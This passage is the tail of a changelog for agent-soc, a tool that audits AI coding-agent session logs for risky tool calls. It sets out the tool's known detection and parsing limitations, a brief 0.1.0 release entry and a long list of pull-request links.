- `SECURITY.md`, `CONTRIBUTING.md`, `CODE_OF_CONDUCT.md`, issue and pull
  request templates, `CITATION.cff` and a Dependabot configuration ([#39]).

### Known limitations

- Detection is heuristic and pattern-based: findings are leads to verify, not
  proof of compromise, and a session with no findings may still be unsafe.
- Masking is pattern-based and can miss secrets split by arbitrary
  obfuscation.
- Shell analysis is conservative and literal: aliases, variables, script files
  and non-shell interpreters are unresolved, and unsupported syntax can
  produce a conservative alert or keep a raw suffix.
- Workspace scope is inferred, network findings are command-level, and
  correlation is order-based.
- OpenCode support parses legacy `session`/`part` tables and newer
  `session_v2`/`session_message`/`session_part` tables. Live OpenCode reads
  with WAL or journal sidecars are best-effort and may race a concurrent
  writer.
- JSONL limits can leave large sessions partially scanned.
- agent-soc reads and reports on sessions; it does not prevent actions or
  sandbox the agent.

## 0.1.0 - 2026-12-23

The [original tag](https://github.com/cynkai/agent-soc/tree/v0.1.0) provides
local Claude Code JSONL audits through the CLI and MCP server, with masked
evidence for risky tool calls.

[#1]: https://github.com/cynkai/agent-soc/pull/1
[#2]: https://github.com/cynkai/agent-soc/pull/2
[#3]: https://github.com/cynkai/agent-soc/pull/3
[#4]: https://github.com/cynkai/agent-soc/pull/4
[#5]: https://github.com/cynkai/agent-soc/pull/5
[#6]: https://github.com/cynkai/agent-soc/pull/6
[#7]: https://github.com/cynkai/agent-soc/pull/7
[#8]: https://github.com/cynkai/agent-soc/pull/8
[#9]: https://github.com/cynkai/agent-soc/pull/9
[#10]: https://github.com/cynkai/agent-soc/pull/10
[#11]: https://github.com/cynkai/agent-soc/pull/11
[#12]: https://github.com/cynkai/agent-soc/pull/12
[#13]: https://github.com/cynkai/agent-soc/pull/13
[#14]: https://github.com/cynkai/agent-soc/pull/14
[#15]: https://github.com/cynkai/agent-soc/pull/15
[#16]: https://github.com/cynkai/agent-soc/pull/16
[#17]: https://github.com/cynkai/agent-soc/pull/17
[#18]: https://github.com/cynkai/agent-soc/pull/18
[#19]: https://github.com/cynkai/agent-soc/pull/19
[#20]: https://github.com/cynkai/agent-soc/pull/20
[#21]: https://github.com/cynkai/agent-soc/pull/21
[#22]: https://github.com/cynkai/agent-soc/pull/22
[#23]: https://github.com/cynkai/agent-soc/pull/23
[#24]: https://github.com/cynkai/agent-soc/pull/24
[#25]: https://github.com/cynkai/agent-soc/pull/25
[#26]: https://github.com/cynkai/agent-soc/pull/26
[#27]: https://github.com/cynkai/agent-soc/pull/27
[#28]: https://github.com/cynkai/agent-soc/pull/28
[#29]: https://github.com/cynkai/agent-soc/pull/29
[#30]: https://github.com/cynkai/agent-soc/pull/30
[#31]: https://github.com/cynkai/agent-soc/pull/31
[#32]: https://github.com/cynkai/agent-soc/pull/32
[#33]: https://github.com/cynkai/agent-soc/pull/33
[#34]: https://github.com/cynkai/agent-soc/pull/34
[#35]: https://github.com/cynkai/agent-soc/pull/35
[#36]: https://github.com/cynkai/agent-soc/pull/36
[#37]: https://github.com/cynkai/agent-soc/pull/37
[#38]: https://github.com/cynkai/agent-soc/pull/38
[#39]: https://github.com/cynkai/agent-soc/pull/39
[#40]: https://github.com/cynkai/agent-soc/pull/40
[#41]: https://github.com/cynkai/agent-soc/pull/41
[#42]: https://github.com/cynkai/agent-soc/pull/42
[#43]: https://github.com/cynkai/agent-soc/pull/43
[#44]: https://github.com/cynkai/agent-soc/pull/44
[#45]: https://github.com/cynkai/agent-soc/pull/45
[#46]: https://github.com/cynkai/agent-soc/pull/46
[#47]: https://github.com/cynkai/agent-soc/pull/47
[#48]: https://github.com/cynkai/agent-soc/pull/48
[#49]: https://github.com/cynkai/agent-soc/pull/49
[#50]: https://github.com/cynkai/agent-soc/pull/50
[#51]: https://github.com/cynkai/agent-soc/pull/51
[#52]: https://github.com/cynkai/agent-soc/pull/52
[#53]: https://github.com/cynkai/agent-soc/pull/53
[#54]: https://github.com/cynkai/agent-soc/pull/54
[#55]: https://github.com/cynkai/agent-soc/pull/55
[#56]: https://github.com/cynkai/agent-soc/pull/56
[#57]: https://github.com/cynkai/agent-soc/pull/57
[#58]: https://github.com/cynkai/agent-soc/pull/58
[#59]: https://github.com/cynkai/agent-soc/pull/59
[#60]: https://github.com/cynkai/agent-soc/pull/60
[#61]: https://github.com/cynkai/agent-soc/pull/61
[#62]: https://github.com/cynkai/agent-soc/pull/62
[#63]: https://github.com/cynkai/agent-soc/pull/63
[#64]: https://github.com/cynkai/agent-soc/pull/64
[#65]: https://github.com/cynkai/agent-soc/pull/65
[#66]: https://github.com/cynkai/agent-soc/pull/66
[#67]: https://github.com/cynkai/agent-soc/pull/67
[#68]: https://github.com/cynkai/agent-soc/pull/68
[#69]: https://github.com/cynkai/agent-soc/pull/69
[#70]: https://github.com/cynkai/agent-soc/pull/70
[#71]: https://github.com/cynkai/agent-soc/pull/71
[#72]: https://github.com/cynkai/agent-soc/pull/72
[#73]: https://github.com/cynkai/agent-soc/pull/73
[#74]: https://github.com/cynkai/agent-soc/pull/74
[#75]: https://github.com/cynkai/agent-soc/pull/75
[#76]: https://github.com/cynkai/agent-soc/pull/76
[#77]: https://github.com/cynkai/agent-soc/pull/77
[#78]: https://github.com/cynkai/agent-soc/pull/78
[#79]: https://github.com/cynkai/agent-soc/pull/79
[#81]: https://github.com/cynkai/agent-soc/pull/81
[#82]: https://github.com/cynkai/agent-soc/pull/82
[#83]: https://github.com/cynkai/agent-soc/pull/83
[#84]: https://github.com/cynkai/agent-soc/pull/84
[#85]: https://github.com/cynkai/agent-soc/pull/85
[#86]: https://github.com/cynkai/agent-soc/pull/86
[#88]: https://github.com/cynkai/agent-soc/pull/88
[#89]: https://github.com/cynkai/agent-soc/pull/89
[#90]: https://github.com/cynkai/agent-soc/pull/90
[#91]: https://github.com/cynkai/agent-soc/pull/91
[#92]: https://github.com/cynkai/agent-soc/pull/92
[#93]: https://github.com/cynkai/agent-soc/pull/93
[#94]: https://github.com/cynkai/agent-soc/pull/94
[#95]: https://github.com/cynkai/agent-soc/pull/95
[#96]: https://github.com/cynkai/agent-soc/pull/96
[#97]: https://github.com/cynkai/agent-soc/pull/97
[#98]: https://github.com/cynkai/agent-soc/pull/98
[#99]: https://github.com/cynkai/agent-soc/pull/99
[#100]: https://github.com/cynkai/agent-soc/pull/100
[#101]: https://github.com/cynkai/agent-soc/pull/101
[#102]: https://github.com/cynkai/agent-soc/pull/102
[#103]: https://github.com/cynkai/agent-soc/pull/103
[#104]: https://github.com/cynkai/agent-soc/pull/104
[#105]: https://github.com/cynkai/agent-soc/pull/105
[#106]: https://github.com/cynkai/agent-soc/pull/106
[#107]: https://github.com/cynkai/agent-soc/pull/107
[#108]: https://github.com/cynkai/agent-soc/pull/108
[#109]: https://github.com/cynkai/agent-soc/pull/109
[#110]: https://github.com/cynkai/agent-soc/pull/110
[#111]: https://github.com/cynkai/agent-soc/pull/111
[#112]: https://github.com/cynkai/agent-soc/pull/112
[#113]: https://github.com/cynkai/agent-soc/pull/113
[#114]: https://github.com/cynkai/agent-soc/pull/114
[#115]: https://github.com/cynkai/agent-soc/pull/115
[#116]: https://github.com/cynkai/agent-soc/pull/116
[#117]: https://github.com/cynkai/agent-soc/pull/117
[#118]: https://github.com/cynkai/agent-soc/pull/118
[#119]: https://github.com/cynkai/agent-soc/pull/119
[#120]: https://github.com/cynkai/agent-soc/pull/120
[#121]: https://github.com/cynkai/agent-soc/pull/121
[#123]: https://github.com/cynkai/agent-soc/pull/123
[#124]: https://github.com/cynkai/agent-soc/pull/124
[#125]: https://github.com/cynkai/agent-soc/pull/125
[#126]: https://github.com/cynkai/agent-soc/pull/126
[#127]: https://github.com/cynkai/agent-soc/pull/127
[#128]: https://github.com/cynkai/agent-soc/pull/128
[#129]: https://github.com/cynkai/agent-soc/pull/129
[#130]: https://github.com/cynkai/agent-soc/pull/130
[#131]: https://github.com/cynkai/agent-soc/pull/131
[#132]: https://github.com/cynkai/agent-soc/pull/132
[#133]: https://github.com/cynkai/agent-soc/pull/133
[#134]: https://github.com/cynkai/agent-soc/pull/134
[#135]: https://github.com/cynkai/agent-soc/pull/135
[#136]: https://github.com/cynkai/agent-soc/pull/136
[#137]: https://github.com/cynkai/agent-soc/pull/137
[#138]: https://github.com/cynkai/agent-soc/pull/138
[#139]: https://github.com/cynkai/agent-soc/pull/139
[#140]: https://github.com/cynkai/agent-soc/pull/140
[#141]: https://github.com/cynkai/agent-soc/pull/141
[#142]: https://github.com/cynkai/agent-soc/pull/142
[#143]: https://github.com/cynkai/agent-soc/pull/143
[#144]: https://github.com/cynkai/agent-soc/pull/144
[#145]: https://github.com/cynkai/agent-soc/pull/145
[#146]: https://github.com/cynkai/agent-soc/pull/146
[#147]: https://github.com/cynkai/agent-soc/pull/147
[#148]: https://github.com/cynkai/agent-soc/pull/148
[#151]: https://github.com/cynkai/agent-soc/pull/151
[#152]: https://github.com/cynkai/agent-soc/pull/152
[#153]: https://github.com/cynkai/agent-soc/pull/153
[#154]: https://github.com/cynkai/agent-soc/pull/154
[#155]: https://github.com/cynkai/agent-soc/pull/155
[#156]: https://github.com/cynkai/agent-soc/pull/156
[#157]: https://github.com/cynkai/agent-soc/pull/157
[#158]: https://github.com/cynkai/agent-soc/pull/158
[#159]: https://github.com/cynkai/agent-soc/pull/159
[#160]: https://github.com/cynkai/agent-soc/pull/160
[#161]: https://github.com/cynkai/agent-soc/pull/161
[#162]: https://github.com/cynkai/agent-soc/pull/162
[#163]: https://github.com/cynkai/agent-soc/pull/163
[#164]: https://github.com/cynkai/agent-soc/pull/164
[#165]: https://github.com/cynkai/agent-soc/pull/165
[#166]: https://github.com/cynkai/agent-soc/pull/166
[#167]: https://github.com/cynkai/agent-soc/pull/167
[#168]: https://github.com/cynkai/agent-soc/pull/168
[#169]: https://github.com/cynkai/agent-soc/pull/169
[#170]: https://github.com/cynkai/agent-soc/pull/170
[#171]: https://github.com/cynkai/agent-soc/pull/171
[#172]: https://github.com/cynkai/agent-soc/pull/172
[#173]: https://github.com/cynkai/agent-soc/pull/173
[#174]: https://github.com/cynkai/agent-soc/pull/174
[#175]: https://github.com/cynkai/agent-soc/pull/175
[#176]: https://github.com/cynkai/agent-soc/pull/176
[#177]: https://github.com/cynkai/agent-soc/pull/177
[#178]: https://github.com/cynkai/agent-soc/pull/178
[#188]: https://github.com/cynkai/agent-soc/pull/188
[#189]: https://github.com/cynkai/agent-soc/pull/189
[#190]: https://github.com/cynkai/agent-soc/pull/190
[#191]: https://github.com/cynkai/agent-soc/pull/191
[#192]: https://github.com/cynkai/agent-soc/pull/192
[#193]: https://github.com/cynkai/agent-soc/pull/193
[#194]: https://github.com/cynkai/agent-soc/pull/194
[#195]: https://github.com/cynkai/agent-soc/pull/195
[#196]: https://github.com/cynkai/agent-soc/pull/196
[#197]: https://github.com/cynkai/agent-soc/pull/197
[#198]: https://github.com/cynkai/agent-soc/pull/198
[#199]: https://github.com/cynkai/agent-soc/pull/199
[#200]: https://github.com/cynkai/agent-soc/pull/200
[#201]: https://github.com/cynkai/agent-soc/pull/201
[#202]: https://github.com/cynkai/agent-soc/pull/202
[#203]: https://github.com/cynkai/agent-soc/pull/203
[#204]: https://github.com/cynkai/agent-soc/pull/204
[#205]: https://github.com/cynkai/agent-soc/pull/205
[#206]: https://github.com/cynkai/agent-soc/pull/206
[#207]: https://github.com/cynkai/agent-soc/pull/207
[#208]: https://github.com/cynkai/agent-soc/pull/208
[#209]: https://github.com/cynkai/agent-soc/pull/209
[#210]: https://github.com/cynkai/agent-soc/pull/210
[#211]: https://github.com/cynkai/agent-soc/pull/211
[#212]: https://github.com/cynkai/agent-soc/pull/212
[#213]: https://github.com/cynkai/agent-soc/pull/213
[#214]: https://github.com/cynkai/agent-soc/pull/214
[#215]: https://github.com/cynkai/agent-soc/pull/215
[#216]: https://github.com/cynkai/agent-soc/pull/216
[#217]: https://github.com/cynkai/agent-soc/pull/217
[#218]: https://github.com/cynkai/agent-soc/pull/218
[#219]: https://github.com/cynkai/agent-soc/pull/219
[#220]: https://github.com/cynkai/agent-soc/pull/220
[#221]: https://github.com/cynkai/agent-soc/pull/221
[#222]: https://github.com/cynkai/agent-soc/pull/222
[#223]: https://github.com/cynkai/agent-soc/pull/223
[#224]: https://github.com/cynkai/agent-soc/pull/224
[#225]: https://github.com/cynkai/agent-soc/pull/225
[#226]: https://github.com/cynkai/agent-soc/pull/226
[#227]: https://github.com/cynkai/agent-soc/pull/227
[#228]: https://github.com/cynkai/agent-soc/pull/228
[#229]: https://github.com/cynkai/agent-soc/pull/229
[#230]: https://github.com/cynkai/agent-soc/pull/230
[#231]: https://github.com/cynkai/agent-soc/pull/231
[#232]: https://github.com/cynkai/agent-soc/pull/232
[#233]: https://github.com/cynkai/agent-soc/pull/233
[#234]: https://github.com/cynkai/agent-soc/pull/234
[#235]: https://github.com/cynkai/agent-soc/pull/235
[#236]: https://github.com/cynkai/agent-soc/pull/236
[#237]: https://github.com/cynkai/agent-soc/pull/237
[#238]: https://github.com/cynkai/agent-soc/pull/238
[#239]: https://github.com/cynkai/agent-soc/pull/239
[#240]: https://github.com/cynkai/agent-soc/pull/240
[#241]: https://github.com/cynkai/agent-soc/pull/241
[#242]: https://github.com/cynkai/agent-soc/pull/242
[#243]: https://github.com/cynkai/agent-soc/pull/243
[#244]: https://github.com/cynkai/agent-soc/pull/244
[#245]: https://github.com/cynkai/agent-soc/pull/245
[#246]: https://github.com/cynkai/agent-soc/pull/246
[#247]: https://github.com/cynkai/agent-soc/pull/247
[#248]: https://github.com/cynkai/agent-soc/pull/248
[#249]: https://github.com/cynkai/agent-soc/pull/249
[#250]: https://github.com/cynkai/agent-soc/pull/250
[#251]: https://github.com/cynkai/agent-soc/pull/251
[#252]: https://github.com/cynkai/agent-soc/pull/252
[#253]: https://github.com/cynkai/agent-soc/pull/253
[#254]: https://github.com/cynkai/agent-soc/pull/254
[#255]: https://github.com/cynkai/agent-soc/pull/255
[#256]: https://github.com/cynkai/agent-soc/pull/256
[#257]: https://github.com/cynkai/agent-soc/pull/257
[#258]: https://github.com/cynkai/agent-soc/pull/258
[#259]: https://github.com/cynkai/agent-soc/pull/259
[#260]: https://github.com/cynkai/agent-soc/pull/260
[#261]: https://github.com/cynkai/agent-soc/pull/261
[#262]: https://github.com/cynkai/agent-soc/pull/262
[#263]: https://github.com/cynkai/agent-soc/pull/263
[#264]: https://github.com/cynkai/agent-soc/pull/264
[#265]: https://github.com/cynkai/agent-soc/pull/265
[#266]: https://github.com/cynkai/agent-soc/pull/266
[#267]: https://github.com/cynkai/agent-soc/pull/267
[#268]: https://github.com/cynkai/agent-soc/pull/268
[#269]: https://github.com/cynkai/agent-soc/pull/269
[#270]: https://github.com/cynkai/agent-soc/pull/270
[#271]: https://github.com/cynkai/agent-soc/pull/271
[#272]: https://github.com/cynkai/agent-soc/pull/272
[#273]: https://github.com/cynkai/agent-soc/pull/273
[#274]: https://github.com/cynkai/agent-soc/pull/274
[#275]: https://github.com/cynkai/agent-soc/pull/275
[#276]: https://github.com/cynkai/agent-soc/pull/276
[#277]: https://github.com/cynkai/agent-soc/pull/277
[#278]: https://github.com/cynkai/agent-soc/pull/278
[#279]: https://github.com/cynkai/agent-soc/pull/279
[#280]: https://github.com/cynkai/agent-soc/pull/280
[#281]: https://github.com/cynkai/agent-soc/pull/281
[#282]: https://github.com/cynkai/agent-soc/pull/282
[#283]: https://github.com/cynkai/agent-soc/pull/283
[#284]: https://github.com/cynkai/agent-soc/pull/284
[#285]: https://github.com/cynkai/agent-soc/pull/285
[#286]: https://github.com/cynkai/agent-soc/pull/286
[#287]: https://github.com/cynkai/agent-soc/pull/287
[#288]: https://github.com/cynkai/agent-soc/pull/288
[#289]: https://github.com/cynkai/agent-soc/pull/289
[#290]: https://github.com/cynkai/agent-soc/pull/290
[#291]: https://github.com/cynkai/agent-soc/pull/291
[#292]: https://github.com/cynkai/agent-soc/pull/292
[#293]: https://github.com/cynkai/agent-soc/pull/293
[#294]: https://github.com/cynkai/agent-soc/pull/294
[#295]: https://github.com/cynkai/agent-soc/pull/295
[#296]: https://github.com/cynkai/agent-soc/pull/296
[#297]: https://github.com/cynkai/agent-soc/pull/297
[#298]: https://github.com/cynkai/agent-soc/pull/298
[#299]: https://github.com/cynkai/agent-soc/pull/299
[#300]: https://github.com/cynkai/agent-soc/pull/300
[#301]: https://github.com/cynkai/agent-soc/pull/301
[#302]: https://github.com/cynkai/agent-soc/pull/302
[#303]: https://github.com/cynkai/agent-soc/pull/303
[#304]: https://github.com/cynkai/agent-soc/pull/304
[#305]: https://github.com/cynkai/agent-soc/pull/305
[#306]: https://github.com/cynkai/agent-soc/pull/306
[#308]: https://github.com/cynkai/agent-soc/pull/308
[#309]: https://github.com/cynkai/agent-soc/pull/309
[#310]: https://github.com/cynkai/agent-soc/pull/310
[#311]: https://github.com/cynkai/agent-soc/pull/311
[#323]: https://github.com/cynkai/agent-soc/pull/323
[#324]: https://github.com/cynkai/agent-soc/pull/324
[#325]: https://github.com/cynkai/agent-soc/pull/325
[#326]: https://github.com/cynkai/agent-soc/pull/326
